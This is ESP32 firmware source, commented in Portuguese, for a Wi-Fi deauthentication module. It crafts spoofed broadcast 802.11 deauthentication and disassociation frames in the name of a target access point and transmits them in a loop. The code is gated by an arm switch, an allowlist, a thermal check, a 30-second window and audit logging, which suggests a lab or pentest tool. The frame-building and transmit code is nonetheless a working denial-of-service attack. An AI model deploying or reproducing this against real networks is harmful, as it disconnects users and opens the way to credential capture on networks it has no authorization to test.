#include "Deauth.h"
#include "RedGate.h"
#include "WiFiTools.h"
#include <WiFi.h>
#include <esp_wifi.h>

// ---------------------------------------------------------------------------
// Limites de laboratorio
// ---------------------------------------------------------------------------
static const uint32_t DEAUTH_WINDOW_MS      = 30000;  // janela maxima por ativacao
static const uint32_t DEAUTH_MIN_INTERVAL_MS = 20;
static const uint32_t DEAUTH_MAX_INTERVAL_MS = 2000;
static const int      DEAUTH_TX_ABORT        = 8;      // falhas consecutivas => stop
static const uint8_t  DEAUTH_MIN_CH          = 1;
static const uint8_t  DEAUTH_MAX_CH          = 14;

static bool               s_active = false;
static uint8_t            s_bssid[6] = {0};
static uint8_t            s_channel = 1;
static uint32_t           s_interval = 100;
static uint32_t           s_last_tx = 0;
static uint32_t           s_deadline = 0;
static uint32_t           s_frames = 0;
static int                s_target_idx = -1;
static int                s_tx_err = 0;
static char               s_result[48] = "IDLE";
static Deauth::StatusCb   s_cb = nullptr;

// Buffer de frame fica em .bss (DRAM), nao na stack.
static uint8_t            s_frame[26];

static void macToStr(const uint8_t b[6], char* out /*>=18*/) {
    snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X", b[0],b[1],b[2],b[3],b[4],b[5]);
}

static void emit(const char* msg, uint32_t color) {
    Serial.println(msg);
    if (s_cb) s_cb(msg, color);
}

static void setResult(const char* r) {
    snprintf(s_result, sizeof(s_result), "%s", r);
}

// ---------------------------------------------------------------------------
// 1 frame de gerenciamento: FC0 (0xC0 deauth / 0xA0 disassoc), DA broadcast,
// SA = BSSID, BSSID = BSSID, reason code de 2 bytes. Total 26 bytes.
// ---------------------------------------------------------------------------
static bool txOne(uint8_t fc0, const uint8_t bssid[6]) {
    memset(s_frame, 0, sizeof(s_frame));
    s_frame[0]  = fc0;
    s_frame[1]  = 0x00;                       // FC2: flags de subtipo
    memset(s_frame + 4, 0xFF, 6);             // addr1 = broadcast
    memcpy(s_frame + 10, bssid, 6);           // addr2 = SA (BSSID)
    memcpy(s_frame + 16, bssid, 6);           // addr3 = BSSID
    s_frame[24] = 0x00;                       // seq
    s_frame[25] = (fc0 == 0xC0) ? 0x01 : 0x07; // reason: unspecified / class3
    return esp_wifi_80211_tx(WIFI_IF_STA, s_frame, sizeof(s_frame), false) == ESP_OK;
}

static void ensureRadioOn() {
    if (WiFi.getMode() == WIFI_MODE_NULL) WiFi.mode(WIFI_STA);  // inicia o driver
}

// Proximo alvo allowlistado do inventario (ciclico). false = nada elegivel.
static bool pickNextTarget(int& idx) {
    int n = WiFiTools::getAPCount();
    if (n <= 0) return false;
    if (RedGate::allowlistCount() == 0) RedGate::loadAllowlist();
    for (int step = 1; step <= n; step++) {
        int i = ((idx < 0 ? 0 : idx) + step) % n;
        SniffedDevice d = WiFiTools::getAP(i);
        if (RedGate::isAllowlisted(d.bssid)) { idx = i; return true; }
    }
    return false;
}

// ---------------------------------------------------------------------------
// API
// ---------------------------------------------------------------------------
void Deauth::init() {
    s_active = false;
    s_frames = 0;
    s_target_idx = -1;
    s_interval = 100;
    setResult("IDLE");
    Serial.println("[Deauth] modulo RED inicializado (gates: RedGate)");
}

void Deauth::setStatusCallback(StatusCb cb) { s_cb = cb; }

void Deauth::setInterval(uint32_t ms) {
    if (ms < DEAUTH_MIN_INTERVAL_MS) ms = DEAUTH_MIN_INTERVAL_MS;
    if (ms > DEAUTH_MAX_INTERVAL_MS) ms = DEAUTH_MAX_INTERVAL_MS;
    s_interval = ms;
}

bool Deauth::isActive() { return s_active; }
int  Deauth::framesSent() { return (int)s_frames; }
int  Deauth::targetIndex() { return s_target_idx; }
const char* Deauth::lastResult() { return s_result; }

int Deauth::secondsRemaining() {
    if (!s_active) return 0;
    int32_t left = (int32_t)(s_deadline - millis());
    return left > 0 ? (left + 999) / 1000 : 0;
}

void Deauth::cycleTarget() {
    if (!pickNextTarget(s_target_idx)) {
        setResult("NO_ALLOWLISTED_TARGET");
        RedGate::audit("DEAUTH", nullptr, "cycle", "NO_ALLOWLISTED_TARGET");
        emit("[Deauth] nenhum AP allowlistado no inventario (rode um scan)", 0xFF6060);
        return;
    }
    SniffedDevice d = WiFiTools::getAP(s_target_idx);
    char m[18];
    macToStr(d.bssid, m);
    char msg[64];
    snprintf(msg, sizeof(msg), "[Deauth] alvo: %s ch%d", m, d.channel);
    emit(msg, 0xFFB000);
}

bool Deauth::startAuto() {
    if (!pickNextTarget(s_target_idx)) {
        setResult("NO_ALLOWLISTED_TARGET");
        RedGate::audit("DEAUTH", nullptr, "start", "NO_ALLOWLISTED_TARGET");
        emit("[Deauth] RECUSA: nenhum AP allowlistado no inventario", 0xFF3232);
        return false;
    }
    SniffedDevice d = WiFiTools::getAP(s_target_idx);
    return start(d.bssid, (uint8_t)d.channel);
}

bool Deauth::start(const uint8_t bssid[6], uint8_t channel) {
    if (!bssid) {
        setResult("REFUSED_NO_TARGET");
        RedGate::audit("DEAUTH", nullptr, "start", "REFUSED_NO_TARGET");
        return false;
    }
    if (channel < DEAUTH_MIN_CH || channel > DEAUTH_MAX_CH) {
        setResult("REFUSED_BAD_CHANNEL");
        RedGate::audit("DEAUTH", bssid, "start", "REFUSED_BAD_CHANNEL");
        return false;
    }
    // ---- Gates: ARM + allowlist + termico (cada recusa ja e auditada) ------
    const char* why = RedGate::checkTarget("DEAUTH", bssid);
    if (why) { setResult(why); return false; }

    if (s_active) stop("RESTART");
    ensureRadioOn();
    WiFiTools::claimRadio();                    // pausa o hopping do sniffer
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    WiFiTools::current_channel = channel;

    memcpy(s_bssid, bssid, 6);
    s_channel = channel;
    s_active = true;
    s_frames = 0;
    s_tx_err = 0;
    s_last_tx = 0;                              // TX imediato no proximo tick
    s_deadline = millis() + DEAUTH_WINDOW_MS;
    setResult("OK");

    char m[18], msg[96];
    macToStr(bssid, m);
    RedGate::audit("DEAUTH", bssid, "start", m);
    snprintf(msg, sizeof(msg), "[Deauth] ATIVO: %s ch%u (janela %u s)",
             m, channel, (unsigned)(DEAUTH_WINDOW_MS / 1000));
    emit(msg, 0xFF7000);
    return true;
}

void Deauth::stop(const char* reason) {
    if (!s_active) return;
    s_active = false;
    WiFiTools::releaseRadio();
    RedGate::audit("DEAUTH", s_bssid, "stop", reason ? reason : "");
    char m[18], msg[96];
    macToStr(s_bssid, m);
    snprintf(msg, sizeof(msg), "[Deauth] parado (%s): %s frames", reason ? reason : "?", m);
    emit(msg, 0x808080);
    setResult(reason ? reason : "STOPPED");
}

void Deauth::setEnabled(bool en) {
    if (en) startAuto();
    else    stop("UI_OFF");
}

void Deauth::tick() {
    if (!s_active) return;
    uint32_t now = millis();

    // Janela maxima (auto-stop) — invariante de seguranca.
    if ((int32_t)(now - s_deadline) >= 0) { stop("WINDOW_DONE"); return; }

    // Gates continuos: se o ARM cair ou o SoC esquentar, corta na hora.
    if (!RedGate::isArmed())     { RedGate::audit("DEAUTH", s_bssid, "abort", "ARM_LOST");
                                   stop("ARM_LOST"); return; }
    if (!RedGate::thermalOk())   { RedGate::audit("DEAUTH", s_bssid, "abort", "THERMAL");
                                   stop("THERMAL"); return; }

    if (s_last_tx != 0 && (now - s_last_tx) < s_interval) return;
    s_last_tx = now;

    bool ok = txOne(0xC0, s_bssid) | txOne(0xA0, s_bssid);
    if (ok) { s_frames += 2; s_tx_err = 0; }
    else if (++s_tx_err >= DEAUTH_TX_ABORT) {
        RedGate::audit("DEAUTH", s_bssid, "abort", "TX_FAILED");
        stop("TX_FAILED");
    }
}
